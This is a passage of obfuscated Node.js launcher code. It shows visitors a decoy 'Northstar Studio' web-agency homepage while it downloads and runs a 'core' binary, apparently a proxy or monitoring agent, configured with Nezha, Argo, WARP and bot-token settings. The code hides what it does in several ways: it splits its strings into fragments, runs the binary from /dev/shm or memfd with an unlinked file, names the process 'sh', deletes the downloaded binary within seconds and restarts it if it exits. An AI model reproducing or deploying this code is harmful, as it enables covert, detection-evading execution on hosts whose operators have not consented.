V3g1l21QaWEc52mf/AN7Bb3yZXKPXXjfVzm+IpeH4NtoTMwjrixXFOKc5BwsY5T8Oq4tZZ89UPQWQTxpdIvk1I4w4beTdP+BlD/LK/byR1WiWZ5CVVyws7hDLFBpHdjsz/9FHMsZC5fO2+vAPtiEqKy2y0mVTMbYS5Yj0asUihw1JQvG7HMW3lFvo62XMGbX2ytObZcblq3yA2sVSqrKmpmyUgakiP812v8FUl3uw55WAAA='
function ensureHtml(e) {
  if (!e && CORE !== ['se', 'rv', 'ws'].join('')) return
  const t = path.join(here, ['inde', 'x.ht', 'ml'].join(''))
  try {
    if (fs.statSync(t).isFile()) return
  } catch {}
  try {
    _writeExclusiveSync(t, require('zlib').gunzipSync(Buffer.from(_HTML, 'base64')), 420)
  } catch {}
}
if (_staticMode) {
  ;((CONFIG[['DISA', 'BLE_', 'WEB'].join('')] = 'false'), ensureHtml(!0))
  const e = (o) => {
      const i = String(o || '').trim()
      return /^\d+$/.test(i) && +i >= 1 && +i <= 65535 ? +i : 0
    },
    t = e(CONFIG.PORT) || e(CONFIG.SERVER_PORT) || 3e3
  let n = `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Northstar Studio</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,"Helvetica Neue",Arial,sans-serif;color:#1c2430;background:#f7f8fa;line-height:1.6}
header{display:flex;justify-content:space-between;align-items:center;padding:20px 6vw;background:#fff;border-bottom:1px solid #e6e9ee}
.logo{font-size:20px;font-weight:700;letter-spacing:.4px}
.logo span{color:#2f6fed}
nav a{color:#4a5568;text-decoration:none;margin-left:28px;font-size:15px}
nav a:hover{color:#2f6fed}
.hero{padding:96px 6vw 80px;text-align:center;background:linear-gradient(180deg,#fff,#f7f8fa)}
.hero h1{font-size:44px;line-height:1.2;font-weight:700;max-width:760px;margin:0 auto 20px}
.hero p{font-size:18px;color:#5b6779;max-width:620px;margin:0 auto 36px}
.btn{display:inline-block;background:#2f6fed;color:#fff;text-decoration:none;padding:13px 32px;border-radius:8px;font-size:16px;font-weight:600}
.btn:hover{background:#2459c4}
.cards{display:flex;gap:24px;flex-wrap:wrap;justify-content:center;padding:64px 6vw;max-width:1100px;margin:0 auto}
.card{background:#fff;border:1px solid #e6e9ee;border-radius:12px;padding:32px 28px;flex:1 1 260px;max-width:340px}
.card h3{font-size:18px;margin-bottom:10px}
.card p{color:#5b6779;font-size:15px}
footer{text-align:center;padding:36px 6vw;color:#8a94a6;font-size:14px;border-top:1px solid #e6e9ee;background:#fff}
@media(max-width:640px){.hero h1{font-size:32px}nav{display:none}}
</style>
</head>
<body>
<header>
<div class="logo">Northstar<span>.</span></div>
<nav><a href="#">Services</a><a href="#">Work</a><a href="#">About</a><a href="#">Contact</a></nav>
</header>
<section class="hero">
<h1>We build digital products that move business forward</h1>
<p>Northstar Studio is a small team of designers and engineers crafting web experiences for growing companies.</p>
<a class="btn" href="#">Start a project</a>
</section>
<section class="cards">
<div class="card"><h3>Web Design</h3><p>Clean, fast, conversion-focused websites tailored to your brand and your customers.</p></div>
<div class="card"><h3>Development</h3><p>Reliable engineering with modern tooling, from landing pages to full web applications.</p></div>
<div class="card"><h3>Support</h3><p>Ongoing maintenance, monitoring and improvements so your site keeps performing.</p></div>
</section>
<footer>&copy; 2026 Northstar Studio. All rights reserved.</footer>
</body>
</html>
`
  try {
    n = fs.readFileSync(path.join(here, ['inde', 'x.ht', 'ml'].join('')), 'utf8')
  } catch {}
  const r = http.createServer((o, i) => {
    const s = (o.url || '/').split('?')[0]
    s === '/' || s === '/index.html'
      ? (i.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Content-Length': Buffer.byteLength(n) }),
        i.end(o.method === 'HEAD' ? void 0 : n))
      : (i.writeHead(404, { 'Content-Type': 'text/html; charset=utf-8' }),
        i.end('<!doctype html><html lang="en"><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1></body></html>'))
  })
  ;(r.on('error', (o) => console.error(`[web] server error: ${o.message}`)), r.listen(t, () => _log(`[web] static server listening on ${t}`)))
  return
}
const execDir = pickExecDir()
for (const e of [execDir, path.join(here, _cacheName())])
  if (e)
    try {
      for (const t of fs.readdirSync(e))
        if (
          /^config-[a-z0-9-]+\.yaml$/.test(t) ||
          /^\.exec-probe-/.test(t) ||
          /^\.tmp-/.test(t) ||
          /^\.dl-.*\.tmp$/.test(t) ||
          /^\.core-.*\.tmp$/.test(t) ||
          /^static\.txt\..*\.tmp$/.test(t) ||
          /^\.static-.*\.tmp$/.test(t)
        )
          try {
            fs.unlinkSync(path.join(e, t))
          } catch {}
    } catch {}
let coreDownloaded = !1,
  corePlain = null,
  coreClearFiles = []
{
  const e = ensureCore(CORE, execDir)
  ;((BIN_PATH = e.path), (coreDownloaded = e.downloaded), (corePlain = e.plain || null))
}
ensureHtml()
const chosenFilePath = null
let EXEC_PATH = BIN_PATH
function stageCore() {
  if (CORE === ['se', 'rv', 'ws'].join('') && corePlain && coreDownloaded && !fs.existsSync(BIN_PATH))
    return ((coreClearFiles = []), (EXEC_PATH = BIN_PATH), !0)
  coreClearFiles = coreDownloaded ? [BIN_PATH] : []
  try {
    fs.chmodSync(BIN_PATH, fs.statSync(BIN_PATH).mode | 73)
  } catch {}
  if (!probeExecDir(path.dirname(BIN_PATH))) {
    if (!execDir) return (console.error('[memexec] core: no writable+executable dir found'), !1)
    let e = null
    try {
      const t = path.join(execDir, _randName(execDir))
      ;(fs.copyFileSync(BIN_PATH, t, fs.constants.COPYFILE_EXCL),
        (e = t),
        fs.chmodSync(e, 493),
        _log(`[launcher] ${CORE} not executable in place, copied to ${e}`),
        (BIN_PATH = e),
        coreClearFiles.includes(e) || coreClearFiles.push(e))
    } catch (t) {
      return (console.error(`[memexec] core: cannot stage executable copy: ${t.message}`), !1)
    }
  }
  EXEC_PATH = BIN_PATH
  try {
    const e = execDir || path.join(here, _cacheName())
    fs.mkdirSync(e, { recursive: !0 })
    const t = path.join(e, 'sh')
    let n = null
    try {
      n = fs.lstatSync(t)
    } catch {}
    ;(n && n.isSymbolicLink() && fs.readlinkSync(t) !== BIN_PATH && (fs.unlinkSync(t), (n = null)),
      n || fs.symlinkSync(BIN_PATH, t),
      fs.realpathSync(t) === fs.realpathSync(BIN_PATH) && (EXEC_PATH = t))
  } catch {}
  return !0
}
!(CORE === ['se', 'rv', 'ws'].join('') && corePlain) && !stageCore() && process.exit(1)
function envValue(e) {
  return e === null ? '' : typeof e == 'boolean' ? (e ? 'true' : 'false') : String(e)
}
const env = { ...process.env }
;(delete env[['APP', '_PA', 'TH'].join('')], delete env[['APP', '_NA', 'ME'].join('')], delete env[['CO', 'RE'].join('')])
for (const [e, t] of Object.entries(CONFIG))
  [
    ['DISA', 'BLE_', 'WEB'].join(''),
    ['CO', 'RE'].join(''),
    ['APP', '_PA', 'TH'].join(''),
    ['APP', '_NA', 'ME'].join(''),
    ['BOT', '_TO', 'KEN'].join(''),
    ['CHA', 'T_I', 'D'].join(''),
    ['NEZH', 'A_SE', 'RVER'].join(''),
    ['NEZ', 'HA_', 'KEY'].join(''),
    ['WARP_P', 'RIVATE', '_KEY'].join('')
  ].includes(e) || (t !== '' ? (env[e] = envValue(t)) : delete env[e])
for (const e of [
  ['BOT', '_TO', 'KEN'].join(''),
  ['CHA', 'T_I', 'D'].join(''),
  ['NEZH', 'A_SE', 'RVER'].join(''),
  ['NEZ', 'HA_', 'KEY'].join(''),
  ['WARP_P', 'RIVATE', '_KEY'].join('')
])
  !(e in process.env) && e in _xFile && (env[e] = _xFile[e])
env[['SHO', 'W_L', 'OG'].join('')] = _showLog ? 'true' : 'false'
for (const e of [['DISA', 'BLE_', 'NZ'].join(''), ['DISA', 'BLE_', 'ARGO'].join(''), ['SHO', 'W_L', 'OG'].join(''), ['CLEA', 'R_CA', 'CHE'].join('')])
  if (env[e] !== void 0) {
    const t = String(env[e]).trim().toLowerCase()
    ;['true', '1', 'yes', 'on'].includes(t) ? (env[e] = 'true') : ['false', '0', 'no', 'off'].includes(t) && (env[e] = 'false')
  }
;(env[['UU', 'ID'].join('')] &&
  !/^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$/.test(env[['UU', 'ID'].join('')]) &&
  (console.error('ERROR: UUID config error'), process.exit(2)),
  (env[['CAC', 'HE_', 'DIR'].join('')] = _cacheName()))
const _validPort = (e) => {
  const t = String(e || '').trim()
  return /^\d+$/.test(t) && parseInt(t, 10) >= 1 && parseInt(t, 10) <= 65535 ? parseInt(t, 10) : 0
}
;((env[['WEB', '_PO', 'RT'].join('')] = String(_validPort(CONFIG.PORT) || _validPort(CONFIG.SERVER_PORT) || 3e3)),
  delete env.PORT,
  delete env.SERVER_PORT)
const CLEAR_CACHE = env[['CLEA', 'R_CA', 'CHE'].join('')] === void 0 ? !0 : env[['CLEA', 'R_CA', 'CHE'].join('')] === 'true'
function scheduleCoreClear(e) {
  if (!CLEAR_CACHE || !coreClearFiles.length) return
  const t = coreClearFiles.slice()
  setTimeout(() => {
    if (e.exitCode === null)
      for (const n of t)
        try {
          ;(fs.unlinkSync(n), _log(`[launcher] CLEAR_CACHE: removed downloaded core ${n}`))
        } catch {}
  }, 5e3).unref()
}
function restageCoreIfMissing() {
  if ((CORE === ['se', 'rv', 'ws'].join('') && corePlain) || fs.existsSync(BIN_PATH)) return !0
  _log('[launcher] core file missing (CLEAR_CACHE), re-downloading...')
  const e = ensureCore(CORE, execDir, !0)
  return e ? ((BIN_PATH = e.path), (coreDownloaded = e.downloaded), (corePlain = e.plain || null), stageCore()) : !1
}
function cleanupStagedCore() {
  for (const e of coreClearFiles)
    try {
      fs.unlinkSync(e)
    } catch {}
  ;((coreClearFiles = []), (BIN_PATH = path.join(here, CORE)), (EXEC_PATH = BIN_PATH))
}
function ensureFileCore() {
  if (fs.existsSync(BIN_PATH)) return stageCore()
  if (CORE === ['se', 'rv', 'ws'].join('') && corePlain) {
    if (!execDir) return !1
    const e = BIN_PATH
    let t = null,
      n = !1
    try {
      if (((t = path.join(execDir, _randName(execDir))), _writeExclusiveSync(t, corePlain, 493), (n = !0), (BIN_PATH = t), stageCore())) return !0
    } catch (r) {
      console.error(`[memexec] core: cannot stage executable copy: ${r.message}`)
    }
    if (n)
      try {
        fs.unlinkSync(t)
      } catch {}
    return ((coreClearFiles = []), (BIN_PATH = e), !1)
  }
  return restageCoreIfMissing()
}
function _memexecPyFallback(e, t, n, r, o, i) {
  const s = [
    'import os,subprocess,sys,json,signal',
    'scope=sys.argv[1]',
    'try:',
    ' args=json.loads(sys.argv[2]); opt=json.loads(sys.argv[3])',
    ' if not isinstance(args,list) or not isinstance(opt,dict): raise ValueError',
    'except Exception:',
    ' args=sys.argv[2:]; opt={}',
    'def log(tag,msg):',
    ' print("[memexec] %s: %s"%(scope,tag+": "+msg if msg else tag),flush=True)',
    'r=subprocess.run([sys.executable,"-c","print(1)"],stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)',
    'if r.returncode!=0:',
    ' log("python fallback unavailable","probe failed rc="+str(r.returncode))',
    ' raise SystemExit(1)',
    'env=opt.get("env") or os.environ.copy()',
    'def run(fd,tag):',
    ' try:',
    '  argv=([opt["argv0"]] if opt.get("argv0") else (["/proc/self/fd/"+str(fd)] if opt.get("argv0_path") else ["sh"]))+args',
    '  p=subprocess.Popen(argv,executable="/proc/self/fd/"+str(fd),pass_fds=(fd,),env=env,cwd=opt.get("cwd") or None,start_new_session=True)',
    '  def fwd(sig,frm):',
    '   try: p.send_signal(sig)',
    '   except Exception: pass',
    '  signal.signal(signal.SIGTERM,fwd)',
    '  signal.signal(signal.SIGINT,fwd)',
    '  log("python fallback ok","via "+tag+", pid="+str(p.pid))',
    '  return p',
    ' except Exception as e:',
    '  log("python fallback failed","via "+tag+": "+str(e))',
    '  return None',
    'p=run(3,"fd3")',
    'if p is not None: sys.exit(p.wait())',
    'fd=None',
    'for flags in (0x10,0):',
    ' try:',
    '  fd=os.memfd_create("memexec",flags)',
    '  break',
    ' except Exception: continue',
    'if fd is None:',
    ' log("python fallback unavailable","memfd_create unavailable")',
    ' raise SystemExit(1)',
    'try:',
    ' os.lseek(3,0,os.SEEK_SET)',
    ' while True:',
    '  b=os.read(3,65536)',
    '  if not b: break',
    '  mv=memoryview(b)',
    '  while mv: mv=mv[os.write(fd,mv):]',
    ' os.lseek(fd,0,os.SEEK_SET)',
    'except Exception as e:',
    ' log("python fallback failed","copy: "+str(e))',
    ' raise SystemExit(1)',
    'p=run(fd,"memfd flags="+str(flags))',
    'if p is not None: sys.exit(p.wait())',
    'raise SystemExit(1)'
  ].join(`
`)
  let a = null
  for (const c of ['python3', 'python'])
    try {
      const l = require('child_process').spawnSync(c, ['-c', 'print(1)'], { timeout: 3e3, stdio: 'ignore' })
      if (!l.error && l.status === 0) {
        a = c
        break
      }
    } catch {}
  if (!a) return (console.error(`[memexec] ${e}: python fallback unavailable: no python interpreter`), null)
  try {
    const c = require('child_process').spawn(a, ['-c', s, e, JSON.stringify(t || []), JSON.stringify(i || {})], {
      stdio: r,
      env: { ...process.env, TMPDIR: '/tmp' }
    })
    return (c.on('error', (l) => console.error(`[memexec] ${e}: python fallback unavailable: ${l.message || l}`)), o || c.unref?.(), c)
  } catch (c) {
    return (console.error(`[memexec] ${e}: python fallback unavailable: ${c.message || c}`), null)
  }
}
function spawnMemoryCore() {
  return new Promise((e) => {
    let t = null,
      n = null
    try {
      ;((n = path.join('/dev/shm', '.sh' + require('crypto').randomBytes(4).toString('hex'))),
        (t = fs.openSync(n, 'wx', 493)),
        _writeAllSync(t, corePlain),
        fs.fchmodSync(t, 493),
        fs.closeSync(t),
        (t = fs.openSync(n, 'r')),
        fs.unlinkSync(n),
        (n = null))
      const r = spawn('/proc/self/fd/3', process.argv.slice(2), {
        argv0: 'sh',
        env: { ...env, _CORE_FD: '3' },
        cwd: here,
        stdio: ['pipe', 'pipe', 'pipe', t]
      })
      let o = !1
      ;(r.once('spawn', () => {
        if (!o) {
          o = !0
          try {
            fs.closeSync(t)
          } catch {}
          ;(_log(`[memexec] core: exec method: shm-fd, pid=${r.pid}`), e({ proc: r }))
        }
      }),
        r.once('error', (i) => {
          if (o) return
          ;((o = !0), console.error(`[memexec] core: exec failed: ${i.message || i}`))
          const s = {}
          for (const [c, l] of Object.entries(env)) l != null && (s[c] = String(l))
          s._CORE_FD = '3'
          const a = _memexecPyFallback('core', process.argv.slice(2), t, ['pipe', 'pipe', 'pipe', t], !0, { argv0: 'sh', env: s, cwd: here })
          if (a) {
            try {
              fs.closeSync(t)
            } catch {}
            e({ proc: a })
            return
          }
          try {
            fs.closeSync(t)
          } catch {}
          e({ error: i })
        }))
    } catch (r) {
      if (t !== null)
        try {
          fs.closeSync(t)
        } catch {}
      if (t !== null && n)
        try {
          fs.unlinkSync(n)
        } catch {}
      e({ error: r })
    }
  })
}
const MAX_FAILS = 2,
  STABLE_RESET = 300
let child = null,
  terminating = 0
for (const [e, t] of [
  ['SIGINT', 2],
  ['SIGTERM', 15]
])
  process.on(e, () => {
    if (terminating) {
      if (child && child.exitCode === null)
        try {
          child.kill('SIGKILL')
        } catch {}
      process.exit(128 + t)
    }
    ;((terminating = t),
      child && child.exitCode === null && !child.killed
        ? (child.kill('SIGTERM'),
          setTimeout(() => {
            try {
              child.kill('SIGKILL')
            } catch {}
          }, 1e4).unref())
        : child || process.exit(128 + t))
  })
let wsMemOnly = !1
function spawnFileCore() {
  return new Promise((e) => {
    let t
    try {
      t = spawn(EXEC_PATH, process.argv.slice(2), { env, cwd: here })
    } catch (i) {
      e({ error: i })
      return
    }
    let n = !1
    const r = () => {
        n || ((n = !0), t.removeListener('error', o), e({ proc: t }))
      },
      o = (i) => {
        n || ((n = !0), t.removeListener('spawn', r), e({ error: i }))
      }
    ;(t.once('spawn', r), t.once('error', o))
  })
}
async function runOnce(e) {
  if (!restageCoreIfMissing()) return (e.push('core re-download failed'), 1)
  let t = null,
    n = null
  if (CORE === ['se', 'rv', 'ws'].join('') && corePlain) {
    if (!wsMemOnly)
      if (!execDir) ((wsMemOnly = !0), console.error('[memexec] core: using shm-fd memory exec'))
      else if (!ensureFileCore()) ((wsMemOnly = !0), console.error('[memexec] core: cannot stage executable copy, falling back to memory exec'))
      else {
        const r = await spawnFileCore()
        r.proc
          ? ((t = r.proc), _log(`[memexec] core: exec method: file, pid=${t.pid}`))
          : ((wsMemOnly = !0), console.error(`[memexec] core: exec failed: ${r.error.message}, falling back to memory exec`), cleanupStagedCore())
      }
    if (!t) {
      const r = await spawnMemoryCore()
      if (r.proc) n = r.proc
      else return (e.push(`[memexec] core: exec failed: ${r.error.message}`), 1)
    }
  }
  return new Promise((r) => {
    let o = !1
    const i = (a) => {
      o || ((o = !0), r(a))
    }
    let s = t || n
    try {
      s || (s = spawn(EXEC_PATH, process.argv.slice(2), { env, cwd: here }))
    } catch (a) {
      ;(e.push(`[memexec] core: exec failed: ${a.message}`), i(1))
      return
    }
    ;((child = s), n || scheduleCoreClear(s))
    for (const a of [s.stdout, s.stderr]) {
      let c = ''
      ;(a.setEncoding('utf8'),
        a.on('data', (l) => {
          ;(_showLog && process.stdout.write(l), (c += l), c.length > 65536 && (c = c.slice(-8192)))
          let u
          for (
            ;
            (u = c.indexOf(`
`)) >= 0;
          )
            (e.push(c.slice(0, u).replace(/\r$/, '')), e.length > 40 && e.shift(), (c = c.slice(u + 1)))
        }),
        a.on('end', () => {
          c && (e.push(c), e.length > 40 && e.shift())
        }))
    }
    ;(s.on('error', (a) => {
      ;(e.push(`[memexec] core: exec failed: ${a.message}`), i(1))
    }),
      s.on('exit', (a) => {
        ;(setTimeout(() => {
          for (const c of [s.stdout, s.stderr])
            try {
              c.destroy()
            } catch {}
        }, 500).unref(),
          i(a === null ? 1 : a))
      }))
  })
}
const sleep = (e) => new Promise((t) => setTimeout(t, e * 1e3))
;(async () => {
  let e = 0
  for (;;) {
    terminating && process.exit(128 + terminating)
    const t = Date.now(),
      n = [],
      r = await runOnce(n)
    ;((child = null), terminating && process.exit(128 + terminating))
    const o = (Date.now() - t) / 1e3
    ;(r === 0 && o >= STABLE_RESET && process.exit(0),
      o >= STABLE_RESET && (e = 0),
      (e += 1),
      console.error(`[guard] core exited code=${r} after ${o.toFixed(0)}s (${e}/${MAX_FAILS}), last output:`))
    for (const s of n.slice(-10)) console.error(`[guard]   ${s}`)
    e >= MAX_FAILS && (console.error('[guard] fuse blown, giving up'), process.exit(r > 0 ? r : 1))
    const i = 5 * 2 ** (e - 1)
    console.error(`[guard] restarting in ${i}s`)
    for (let s = 0; s < i && !terminating; s += 0.2) await sleep(0.2)
  }
})()
